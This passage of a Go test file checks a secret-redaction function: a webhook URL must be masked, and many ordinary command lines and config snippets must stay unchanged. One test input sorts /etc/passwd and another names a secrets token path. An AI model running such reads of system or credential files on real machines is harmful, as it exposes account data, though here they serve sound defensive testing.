		{"teams outlook", "https://outlook." + "office" + ".com/webhook/abc", "https://outlook.office.com/[REDACTED]"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := String(tc.in)
			if got != tc.want {
				t.Errorf("String(%q) = %q, want %q", tc.in, got, tc.want)
			}
			if again := String(got); again != got {
				t.Errorf("not idempotent: %q -> %q", got, again)
			}
		})
	}
}

func TestStringPreservesFlagsAndNamesThatAreNotSecrets(t *testing.T) {
	for _, in := range []string{
		"git push -u origin main",
		"python -u x.py",
		"sort -u -t: -k1 file",
		"sort -ut: -k1,1 /etc/passwd",
		"tool -url=https://host.example.com/x",
		"docker run --rm -u $(id -u):$(id -g) -v $PWD:/w img lint",
		`echo "$(date -u +%Y-%m-%dT%H:%M:%SZ) stop" >> ~/.claude/stop.log`,
		`date -u "+%Y-%m-%d %H:%M:%S"`,
		"pip install -U pkg",
		"tool -u https://host.example.com/x",
		`python -u C:\hooks\x.py`,
		"rsync -au host:/src dst",
		"tool -output:bin",
		`java -Duser.dir=C:\x`,
		`{"max_tokens": "1000", "tokenizer": "x"}`,
		"https://example.com/zoo?monkey=1",
		`TOKEN=""`,
		`TOKEN=''`,
		slackHooks + "/apps",
		"const h = { authorization: req.headers.authorization }",
		"headers: { Authorization: process.env.API_AUTH_HEADER }",
		"authorization: getAuthorizationHeader(),",
		"authorization: required-for-all-requests",
		"authorization:\n    credentials_file: /var/run/secrets/token",
		"Authorization: Bearer\nAccept: */*",
		"wget -U 'Mozilla/5.0 (X11; Linux x86_64) Chrome:1' https://example.com",
		"grep -U foo:bar f",
		"pacman -U pkg:1.tar.zst",
		"mount -U uuid:1 /mnt",
		`docker run -u "$(id -u):$(id -g)" img`,
		`docker run --user "$(id -u):$(id -g)" img`,
		"docker run -u $UID:$GID img",
		"docker run -u ${UID}:${GID} img",
	} {
		if got := String(in); got != in {
			t.Errorf("String(%q) = %q, want unchanged", in, got)
		}
	}
}
